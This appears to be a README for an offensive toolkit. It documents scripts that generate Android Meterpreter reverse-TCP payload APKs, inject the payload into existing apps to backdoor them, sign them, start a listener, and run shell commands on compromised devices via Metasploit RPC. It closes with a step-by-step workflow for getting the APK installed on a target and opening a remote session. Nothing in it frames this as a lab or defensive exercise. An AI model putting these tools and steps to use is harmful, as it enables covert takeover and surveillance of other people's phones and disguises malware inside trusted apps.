# Tool Reference

Quick reference for `apk-tool.sh` and `run-on-target.py`.

---

## apk-tool.sh

**Role:** Generate Android Meterpreter payload, sign APKs, start the reverse-TCP listener.

### Modes

| Command | Description |
|--------|-------------|
| `./apk-tool.sh` | Interactive menu (generate, inject, sign, listen) |
| `./apk-tool.sh generate` | Generate standalone payload APK (prompts for LHOST/LPORT) |
| `./apk-tool.sh generate LHOST=IP LPORT=PORT` | Generate with given listener |
| `./apk-tool.sh generate ... --sign` | Generate and sign in one step |
| `./apk-tool.sh inject` | Inject payload into existing APK (prompts for file, LHOST/LPORT) |
| `./apk-tool.sh inject FILE.apk LHOST=IP LPORT=PORT` | Backdoor existing APK (optional: `--sign`) |
| `./apk-tool.sh sign` | Sign an APK (prompts for filename) |
| `./apk-tool.sh sign FILE.apk` | Sign `FILE.apk` → `FILE-signed.apk` |
| `./apk-tool.sh listen` | Start listener (prompts for LHOST/LPORT) |
| `./apk-tool.sh listen LHOST=IP LPORT=PORT` | Start listener on given IP and port |
| `./apk-tool.sh -h` | Help |

### Requirements

| Mode | Tools |
|------|--------|
| Generate | `msfvenom` (Metasploit) |
| Sign | `keytool`, `jarsigner` (OpenJDK); optional: `zipalign`, `apksigner` |
| Listen | `msfconsole` (Metasploit) |

### Keystore

- First sign creates `~/keystores/android-release.keystore` and asks for a passphrase.
- Save the passphrase; it is required for every future sign.

### Output files

- **Generate:** `fullperm.apk` (unsigned).
- **Inject:** `FILENAME-injected.apk` (payload inside existing app). Sign and install the signed APK.
- **Sign:** `fullperm-signed.apk` (or `FILENAME-signed.apk`). **Install the signed APK** on the device.

---

## run-on-target.py

**Role:** Run shell commands on the target via an active Meterpreter session (uses Metasploit RPC).

### Prerequisites

1. **msfrpcd** running: `msfrpcd -P yourpassword -S` (separate terminal).
2. **Session** already open (listener received a connection from the payload).
3. **Python:** `pip install -r requirements.txt` (pymetasploit3).

### Usage

| Command | Description |
|--------|-------------|
| `./run-on-target.py` | Interactive shell (prompt: `target>`) |
| `./run-on-target.py -c "COMMAND"` | Run one command and print output |
| `./run-on-target.py --start-handler LHOST=IP LPORT=PORT` | Start handler, wait for session, then interactive shell |

### Options

| Option | Description |
|--------|-------------|
| `-p`, `--password` | msfrpcd password (or set `MSFRPC_PASSWORD`) |
| `-H`, `--host` | msfrpcd host (default: 127.0.0.1) |
| `-P`, `--port` | msfrpcd port (default: 55553) |
| `-i`, `--session-id` | Use specific session ID |
| `--wait N` | Wait N seconds for session when using `--start-handler` |

### Examples

```bash
export MSFRPC_PASSWORD=yourpassword
./run-on-target.py
# at target> type: id
# then: exit

./run-on-target.py -p yourpassword -c "cat /proc/version"
./run-on-target.py -p yourpassword --start-handler LHOST=10.0.0.5 LPORT=4444
```

---

## Workflow summary

1. **Listener:** `./apk-tool.sh listen LHOST=YOUR_IP LPORT=4444`
2. **Payload:** `./apk-tool.sh generate LHOST=YOUR_IP LPORT=4444 --sign`
3. **Deploy:** Transfer `fullperm-signed.apk` to target, install, run app.
4. **Session:** Meterpreter session opens in listener terminal.
5. **Commands (optional):** `msfrpcd -P pass -S` then `./run-on-target.py` with password.
